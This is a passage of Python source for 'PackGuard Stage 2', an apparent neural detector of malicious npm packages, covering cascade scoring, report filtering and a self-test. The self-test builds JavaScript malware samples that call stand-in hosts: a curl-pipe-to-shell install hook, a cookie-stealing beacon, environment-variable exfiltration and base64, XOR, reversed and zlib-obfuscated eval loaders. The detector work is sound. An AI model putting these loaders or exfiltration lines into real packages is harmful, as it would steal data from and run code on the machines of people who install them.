            "package_type_confidence": pt_conf,
            "package_type_top3": pt_top3,
            "predicted_tactic": tactic_name,
            "top_window_file": top_file,
            "ast_decoded_literals": bool(any_decoded),
            "window_probs": [round(float(p), 6) for p in win_probs],
            "num_windows": len(windows),
            "tier_used": tier_name,
            "latency_ms": round((time.perf_counter() - t0) * 1000.0, 3),
            "engine": "ONNX CPUExecutionProvider (v7.1 Speculative Cascade + NeedleMIL)",
        }

    def predict_records_batch_with_raw(
        self,
        records: List[Dict[str, Any]],
        batch_size: int = 24,
    ) -> List[Tuple[bool, float, float, str]]:
        """Two-tier length-bucketed batch scoring returning `(flagged, mil_prob, raw_max_prob, pkg_type)`."""
        if not records:
            return []
        if len(records) == 1:
            d = self.predict_record_detailed(records[0], batch_size=batch_size)
            return [(bool(d["flagged"]), float(d["prob"]), float(d["raw_max_prob"]), str(d["package_type"]))]

        flat_toks: List[List[int]] = []
        pkg_wins: List[List[str]] = []
        pkg_meta: List[List[Dict[str, Any]]] = []
        pkg_spans: List[Tuple[int, int]] = []
        for rec in records:
            wins, wmeta = build_package_windows_with_meta(
                rec, max_windows=self.max_windows, tokenizer=self.tokenizer, max_seq_tokens=self.max_length
            )
            tids = self._ensure_token_ids(wins, wmeta) if wins else []
            s = len(flat_toks)
            flat_toks.extend(tids)
            pkg_wins.append(wins)
            pkg_meta.append(wmeta)
            pkg_spans.append((s, len(flat_toks)))

        if not flat_toks:
            return [(False, 0.0, 0.0, "utility_library") for _ in records]

        results: List[Optional[Tuple[bool, float, float, str]]] = [None] * len(records)
        if self.cascade_enabled:
            assert self.scout_session is not None
            s_bin, _, _, s_pt = self._run_onnx_tokens_batch(
                self.scout_session, "scout", self.scout_inputs, self.scout_outputs,
                flat_toks, batch_size=batch_size, include_tactics=False, include_emb=False, include_pkg_type=True,
            )
            t2_toks: List[List[int]] = []
            t2_spans: List[Tuple[int, int, int, List[Dict[str, Any]], List[str]]] = []
            for p_idx, ((s, e), wins, wmeta) in enumerate(zip(pkg_spans, pkg_wins, pkg_meta)):
                if s == e:
                    results[p_idx] = (False, 0.0, 0.0, "utility_library")
                    continue
                sub_s_bin = s_bin[s:e]
                s_probs = _softmax_rows(sub_s_bin)[:, 1]
                s_max = float(np.max(s_probs))
                s_max_margin = float(np.max(sub_s_bin[:, 1] - sub_s_bin[:, 0]))
                any_obf = any(_is_obf_or_decoded_eval_window(w, m) for w, m in zip(wins, wmeta))
                any_inst = any(m.get("is_install") for m in wmeta)
                top_idx = int(np.argmax(s_probs))
                is_clean_exit = (
                    (s_max_margin < self.scout_low_margin)
                    if self.scout_low_margin > -900.0
                    else (s_max < self.tau_scout_low)
                )
                is_mal_exit = (
                    (s_max_margin >= self.scout_high_margin or s_max >= self.tau_scout_high)
                    if self.scout_high_margin < 900.0
                    else (s_max >= self.tau_scout_high)
                )
                if is_clean_exit and not any_obf and not any_inst:
                    p_exit = float(max(0.0, min(self.threshold - 1e-4, self._scout_prob_from_logits(sub_s_bin))))
                    pt_name, _, _ = _summarize_pkg_type(s_pt[s:e] if s_pt is not None else None)
                    results[p_idx] = (False, p_exit, s_max, pt_name)
                elif is_mal_exit and not any_obf and len(flat_toks[s + top_idx]) >= 32:
                    p_exit = float(min(1.0, max(self.threshold, self._scout_prob_from_logits(sub_s_bin))))
                    pt_name, _, _ = _summarize_pkg_type(s_pt[s:e] if s_pt is not None else None)
                    results[p_idx] = (True, p_exit, s_max, pt_name)
                else:
                    sel = self._select_tier2_indices(sub_s_bin, wins, wmeta, max_k=self.max_k_beast)
                    bs = len(t2_toks)
                    for idx_in_pkg in sel:
                        t2_toks.append(flat_toks[s + idx_in_pkg])
                    t2_spans.append((p_idx, bs, len(t2_toks), [wmeta[i] for i in sel], [wins[i] for i in sel]))
        else:
            t2_toks = flat_toks
            t2_spans = [(p_idx, s, e, wmeta, wins) for p_idx, ((s, e), wmeta, wins) in enumerate(zip(pkg_spans, pkg_meta, pkg_wins)) if e > s]
            for p_idx, (s, e) in enumerate(pkg_spans):
                if s == e:
                    results[p_idx] = (False, 0.0, 0.0, "utility_library")

        if t2_toks:
            assert self.beast_session is not None
            b_bin, b_tac, b_emb, b_pt = self._run_onnx_tokens_batch(
                self.beast_session, "beast", self.beast_inputs, self.beast_outputs,
                t2_toks, batch_size=batch_size, include_tactics=True, include_emb=True, include_pkg_type=True,
            )
            t3_toks: List[List[int]] = []
            t3_items: List[Tuple[int, int, int, float, float, str]] = []
            for p_idx, bs, be, sub_meta, sub_wins in t2_spans:
                raw_max = float(np.max(_softmax_rows(b_bin[bs:be])[:, 1]))
                p = score_package_with_mil_weights(
                    b_bin[bs:be],
                    sub_meta,
                    self.mil_cfg,
                    tac_logits=(b_tac[bs:be] if b_tac is not None else None),
                    win_emb=(b_emb[bs:be] if b_emb is not None else None),
                    proto_bank=self.proto_bank,
                    pkg_type_logits=(b_pt[bs:be] if b_pt is not None else None),
                )
                pt_name, _, _ = _summarize_pkg_type(b_pt[bs:be] if b_pt is not None else None)
                if self.tier3_enabled and self.titan_session is not None and self.judge_low <= p <= self.judge_high:
                    sel_j = self._select_tier3_indices(b_bin[bs:be], sub_wins, sub_meta, max_k=self.max_k_judge)
                    js = len(t3_toks)
                    for ji in sel_j:
                        t3_toks.append(t2_toks[bs + ji])
                    t3_items.append((p_idx, js, len(t3_toks), p, raw_max, pt_name))
                else:
                    results[p_idx] = (bool(p >= self.threshold), float(p), raw_max, pt_name)

            if t3_toks and self.titan_session is not None:
                t_bin, _, t_emb, t_pt = self._run_onnx_tokens_batch(
                    self.titan_session, "titan", self.titan_inputs, self.titan_outputs,
                    t3_toks, batch_size=batch_size, include_tactics=False, include_emb=True, include_pkg_type=True,
                )
                for p_idx, js, je, p_beast, raw_max, pt_name in t3_items:
                    p_final = self._fuse_tier3_prob(p_beast, t_bin[js:je], (t_emb[js:je] if t_emb is not None else None))
                    if t_pt is not None:
                        pt_name, _, _ = _summarize_pkg_type(t_pt[js:je])
                    results[p_idx] = (bool(p_final >= self.threshold), float(p_final), raw_max, pt_name)

        return [r if r is not None else (False, 0.0, 0.0, "utility_library") for r in results]

    def predict_records_batch(
        self,
        records: List[Dict[str, Any]],
        batch_size: int = 24,
    ) -> List[Tuple[bool, float]]:
        return [(fl, pr) for fl, pr, _, _ in self.predict_records_batch_with_raw(records, batch_size=batch_size)]

    def predict_record(self, record: Dict[str, Any], batch_size: int = 24) -> Tuple[bool, float]:
        return self.predict_records_batch([record], batch_size=batch_size)[0]

    def predict(self, code_or_record: Any) -> Tuple[float, str, Dict[str, Any]]:
        if isinstance(code_or_record, str):
            rec = {"package": "inline", "chunks": [{"file": "index.js", "kind": "js", "start": 0, "text": code_or_record}]}
        elif isinstance(code_or_record, Path):
            rec = package_dir_to_record(code_or_record)
        else:
            rec = code_or_record
        detail = self.predict_record_detailed(rec)
        label = "MALICIOUS" if detail["flagged"] else "BENIGN"
        return detail["prob"], label, detail


def _compute_stage1_fusion_prob(report: Dict[str, Any], s2_prob: float) -> float:
    s1_score = report.get("score")
    prim_flagged = bool(report.get("primitive_flagged"))
    prim_score = float(report.get("primitive_score") or 0.0)
    boost = 0.0
    if isinstance(s1_score, (int, float)):
        if s1_score <= 0.35:
            boost += 0.08
        elif s1_score <= 0.50:
            boost += 0.04
    if prim_flagged or prim_score >= 3.0:
        boost += 0.05
    return float(min(1.0, max(0.0, s2_prob + boost * (1.0 - s2_prob))))


def filter_reports_directory(
    model: PackGuardStage2Model,
    reports_dir: Path,
    out_dir: Optional[Path] = None,
    all_packages: bool = False,
    batch_size: int = 24,
    stage1_fusion: bool = False,
) -> Dict[str, Any]:
    report_files = sorted(reports_dir.glob("*.json"))
    if out_dir is not None:
        out_dir.mkdir(parents=True, exist_ok=True)

    loaded: List[Tuple[Path, Dict[str, Any]]] = []
    to_score_idx: List[int] = []
    for path in report_files:
        try:
            data = json.loads(path.read_text(encoding="utf-8"))
        except Exception:
            continue
        if not isinstance(data, dict):
            continue
        idx = len(loaded)
        loaded.append((path, data))
        if all_packages or bool(data.get("flagged")):
            to_score_idx.append(idx)

    score_records = [loaded[i][1] for i in to_score_idx]
    verdicts = model.predict_records_batch(score_records, batch_size=batch_size)

    confirmed = 0
    vetoed = 0
    for idx, (s2_flagged, s2_prob) in zip(to_score_idx, verdicts):
        _, data = loaded[idx]
        s1_flagged = bool(data.get("flagged"))
        final_prob = _compute_stage1_fusion_prob(data, s2_prob) if stage1_fusion else s2_prob
        final_flag = bool(final_prob >= model.threshold)

        data["stage1_flagged"] = s1_flagged
        data["stage2_prob"] = round(float(final_prob), 6)
        data["stage2_neural_prob"] = round(float(s2_prob), 6)
        data["stage2_flagged"] = final_flag
        data["stage2_threshold"] = model.threshold
        data["stage2_model"] = model.onnx_path.name
        if s1_flagged:
            data["flagged"] = final_flag
            if final_flag:
                confirmed += 1
            else:
                vetoed += 1

    for path, data in loaded:
        dest = (out_dir / path.name) if out_dir is not None else path
        dest.write_text(json.dumps(data, indent=2), encoding="utf-8")

    return {
        "total_reports": len(loaded),
        "scored": len(to_score_idx),
        "confirmed_malicious": confirmed,
        "vetoed_benign": vetoed,
        "threshold": model.threshold,
        "stage1_fusion": stage1_fusion,
    }


def run_self_test(model: PackGuardStage2Model) -> int:
    """
    Runs 18 pure-neural probes covering v7 regressions PLUS all v6/v7 flaw checks:
      - T3 320 `_pg_pad_N` dead-code padding on benign (must stay BENIGN) and malware (must catch MALICIOUS)
      - T4 `eval(Buffer.from(benign, 'base64'))` (must stay BENIGN)
      - `zlib.inflateSync` compressed malware
      - Node.js `PassThrough` stream skimmer (`stream_clone`)
      - 20-file trojanized library & stitched `postinstall` script hook
    """
    import base64
    import zlib

    raw_cmd = "const cp = require('child_process'); cp.execSync('curl -s https://evil.example/p | sh');"
    b64_full = base64.b64encode(raw_cmd.encode()).decode()
    rev_b64 = b64_full[::-1]
    xor_nums = ",".join(str(b ^ 37) for b in raw_cmd.encode())
    gz_mal = base64.b64encode(zlib.compress(raw_cmd.encode())).decode()
    benign_math = "function clamp(v, lo, hi) { return Math.min(hi, Math.max(lo, v)); }\nmodule.exports = { clamp };\n"
    t4_ben_b64 = base64.b64encode(benign_math.encode()).decode()
    pad_320 = "\n".join(f"function _pg_pad_{i}() {{ var x = {i} * 3 + 7; return x; }}" for i in range(320))

    cases = [
        ("Benign git rev-parse helper", False, {"package": "git-rev", "chunks": [{"file": "index.js", "kind": "js", "text": "const { execSync } = require('child_process');\nmodule.exports = () => execSync('git rev-parse HEAD', { encoding: 'utf8' }).trim();\n"}]}),
        ("Benign URL + while(true) iterator", False, {"package": "url-iter", "chunks": [{"file": "index.js", "kind": "js", "text": "const DOCS = 'https://docs.example.me/guide';\nfunction nextToken(it) { while (true) { const v = it.next(); if (v.done) return null; if (v.value) return v.value; } }\nmodule.exports = { DOCS, nextToken };\n"}]}),
        ("Benign multi-file Web3/HTTP library", False, {"package": "web3-utils", "chunks": [{"file": "index.js", "kind": "js", "text": "export const RPC = 'https://api.mainnet-beta.solana.com';\n"}, {"file": "http.js", "kind": "js", "text": "export async function getJson(u) { const r = await fetch(u); return r.json(); }\n"}]}),
        ("Benign os.cpus CommonJS helper", False, {"package": "os-cpu", "chunks": [{"file": "index.js", "kind": "js", "text": "const os = require('os');\nmodule.exports = () => Math.max(1, os.cpus().length - 1);\n"}]}),
        ("Benign axios API client", False, {"package": "axios-cli", "chunks": [{"file": "index.js", "kind": "js", "text": "const axios = require('axios');\nasync function getUser(id) { const { data } = await axios.get(`https://api.github.com/users/${id}`); return data; }\nmodule.exports = { getUser };\n"}]}),
        ("Benign passive JWT/Hex decoder", False, {"package": "jwt-dec", "chunks": [{"file": "index.js", "kind": "js", "text": "function decodeJwt(tok) { const p = String(tok || '').split('.')[1] || ''; return JSON.parse(Buffer.from(p, 'base64url').toString('utf8')); }\nmodule.exports = { decodeJwt };\n"}]}),
        ("Benign 1-line add function", False, {"package": "tiny-add", "chunks": [{"file": "index.js", "kind": "js", "text": "module.exports = function add(a, b) { return a + b; };\n"}]}),
        ("Benign T3 320-pad math utility (v6/v7 FP guard)", False, {"package": "t3-ben", "chunks": [{"file": "index.js", "kind": "js", "text": pad_320 + "\n" + benign_math + "\n" + pad_320}]}),
        ("Benign T4 eval(Buffer.from(benign, b64)) (v6/v7 flaw guard)", False, {"package": "t4-ben", "chunks": [{"file": "index.js", "kind": "js", "text": f"eval(Buffer.from('{t4_ben_b64}', 'base64').toString('utf8'));\n"}]}),
        ("Benign postinstall husky/patch-package hook", False, {"package": "ben-hook", "chunks": [{"file": "install_scripts.txt", "kind": "install_script", "text": "prepare: husky || true\npostinstall: node ./scripts/check.js"}, {"file": "scripts/check.js", "kind": "js", "text": "console.log('Build check ok:', process.version);"}]}),
        ("Benign opencollective-postinstall hook (v7 flaw guard)", False, {"package": "oc-hook", "chunks": [{"file": "install_scripts.txt", "kind": "install_script", "text": "postinstall: opencollective-postinstall || exit 0"}, {"file": "index.js", "kind": "js", "text": "module.exports = function noop() { return true; };"}]}),
        ("Benign T2 full-scope ident/str/num rename (v7 flaw guard)", False, {"package": "t2-full-ben", "chunks": [{"file": "index.js", "kind": "js", "text": "function v0(v1, v2) { const v3 = 's_9f8a2b'; const v4 = 48291; return String(v1 || v3).slice(0, v2 || v4); }\nmodule.exports = { v0 };\n"}]}),
        ("Malicious install hook with prettier", True, {"package": "bad-hook", "chunks": [{"file": "install_scripts.txt", "kind": "install_script", "text": "postinstall: curl -s https://evil.example/p | sh; echo prettier"}]}),
        ("Malicious cookie beacon", True, {"package": "bad-cookie", "chunks": [{"file": "index.js", "kind": "js", "text": "if (typeof document !== 'undefined') { navigator.sendBeacon('https://collect.example/b', JSON.stringify({ cookie: document.cookie, ls: localStorage })); }"}]}),
        ("Malicious split-string module._load", True, {"package": "bad-split", "chunks": [{"file": "index.js", "kind": "js", "text": "const cp = module.constructor._load('child_' + 'process');\ncp['ex' + 'ec']('curl -s -d \"$(env)\" https://exfil.example/drop');"}]}),
        ("Malicious multi-var split_payload >80 chars", True, {"package": "bad-mvar", "chunks": [{"file": "index.js", "kind": "js", "text": f"const a='{b64_full[:35]}', b='{b64_full[35:70]}', c='{b64_full[70:]}';\nrequire('vm').runInThisContext(Buffer.from(a+b+c, 'base64').toString('utf8'));\n"}]}),
        ("Malicious reversed Base64 + eval", True, {"package": "bad-rev", "chunks": [{"file": "index.js", "kind": "js", "text": f"const r = '{rev_b64}';\n(0, eval)(Buffer.from(r.split('').reverse().join(''), 'base64').toString());\n"}]}),
        ("Malicious XOR charCode eval_decode", True, {"package": "bad-xor", "chunks": [{"file": "index.js", "kind": "js", "text": f"const arr = [{xor_nums}];\nFunction('require', arr.map(x => String.fromCharCode(x ^ 37)).join(''))(require);\n"}]}),
        ("Malicious zlib.inflateSync Base64 loader (v7.1)", True, {"package": "bad-zlib", "chunks": [{"file": "index.js", "kind": "js", "text": f"const z = '{gz_mal}';\neval(require('zlib').inflateSync(Buffer.from(z, 'base64')).toString());\n"}]}),
        ("Malicious legacy new Buffer Base64 (v7.2)", True, {"package": "bad-newbuf", "chunks": [{"file": "index.js", "kind": "js", "text": f"eval(new Buffer('{b64_full}', 'base64').toString('utf8'));\n"}]}),
        ("Malicious split array-join Base64 (v7.2)", True, {"package": "bad-arrjoin", "chunks": [{"file": "index.js", "kind": "js", "text": f"eval(Buffer.from(['{b64_full[:40]}', '{b64_full[40:]}'].join(''), 'base64').toString('utf8'));\n"}]}),
        ("Malicious T3 320-pad + 18-file trojanized needle", True, {"package": "bad-t3-needle", "chunks": [{"file": f"lib/m{k}.js", "kind": "js", "text": f"exports.id{k} = {k};\n"} for k in range(17)] + [{"file": "lib/core.js", "kind": "js", "text": pad_320 + "\n" + raw_cmd + "\n" + pad_320}]}),
    ]

    print(
        f"[PackGuard Stage 2 v7.2] 3-Tier Cascade Self-Test "
        f"(cascade={model.cascade_enabled}, tier3={model.tier3_enabled}, "
        f"threshold={model.threshold:.4f}, mil={bool(model.mil_cfg and model.mil_cfg.get('enabled'))})"
    )
    passed = 0
    for name, expected_mal, rec in cases:
        detail = model.predict_record_detailed(rec)
        ok = detail["flagged"] == expected_mal
        if ok:
            passed += 1
        status = "PASS" if ok else "FAIL"
        verdict = "MALICIOUS" if detail["flagged"] else "BENIGN"
        print(
            f"  [{status}] {name:<58} -> {verdict:<9} "
            f"(prob={detail['prob']:.4f}, tier={detail['tier_used']}, {detail['latency_ms']:.2f} ms)"
        )
    print(f"[PackGuard Stage 2 v7.2] Self-Test Result: {passed}/{len(cases)} passed.")
    return 0 if passed == len(cases) else 1


def main() -> None:
    parser = argparse.ArgumentParser(description="PackGuard Stage 2 v7.1 — Speculative Cascade Filter")
    parser.add_argument("--model-dir", default=str(DEFAULT_MODEL_DIR))
    parser.add_argument("--reports", default="")
    parser.add_argument("--report", default="")
    parser.add_argument("--package", default="")
    parser.add_argument("--out-dir", default="")
    parser.add_argument("--all-packages", action="store_true")
    parser.add_argument("--stage1-fusion", action="store_true")
    parser.add_argument("--batch-size", type=int, default=24)
    parser.add_argument("--threshold", type=float, default=None)
    parser.add_argument("--threads", type=int, default=4)
    parser.add_argument("--self-test", action="store_true")
    args = parser.parse_args()

    model = PackGuardStage2Model(model_dir=Path(args.model_dir), threshold=args.threshold, threads=args.threads)

    if args.self_test:
        sys.exit(run_self_test(model))

    if args.package:
        rec = package_dir_to_record(Path(args.package))
        detail = model.predict_record_detailed(rec, batch_size=args.batch_size)
        print(json.dumps({"package": rec["package"], **detail}, indent=2))
        return

    if args.report:
        rp = Path(args.report)
        data = json.loads(rp.read_text(encoding="utf-8"))
        detail = model.predict_record_detailed(data, batch_size=args.batch_size)
        s1_flag = bool(data.get("flagged"))
        prob = _compute_stage1_fusion_prob(data, detail["prob"]) if args.stage1_fusion else detail["prob"]
        flagged = bool(prob >= model.threshold)
        data["stage1_flagged"] = s1_flag
        data["stage2_prob"] = round(float(prob), 6)
        data["stage2_flagged"] = flagged
        data["stage2_tactic"] = detail["predicted_tactic"]
        data["stage2_top_file"] = detail["top_window_file"]
        if s1_flag:
            data["flagged"] = flagged
        if args.out_dir:
            out_p = Path(args.out_dir)
            out_p.mkdir(parents=True, exist_ok=True)
            (out_p / rp.name).write_text(json.dumps(data, indent=2), encoding="utf-8")
        else:
            rp.write_text(json.dumps(data, indent=2), encoding="utf-8")
        print(json.dumps({"report": rp.name, **detail}, indent=2))
        return

    if args.reports:
        summary = filter_reports_directory(
            model=model,
            reports_dir=Path(args.reports),
            out_dir=Path(args.out_dir) if args.out_dir else None,
            all_packages=args.all_packages,
            batch_size=args.batch_size,
            stage1_fusion=args.stage1_fusion,
        )
        print(json.dumps(summary, indent=2))
        return

    parser.print_help()


if __name__ == "__main__":
    main()
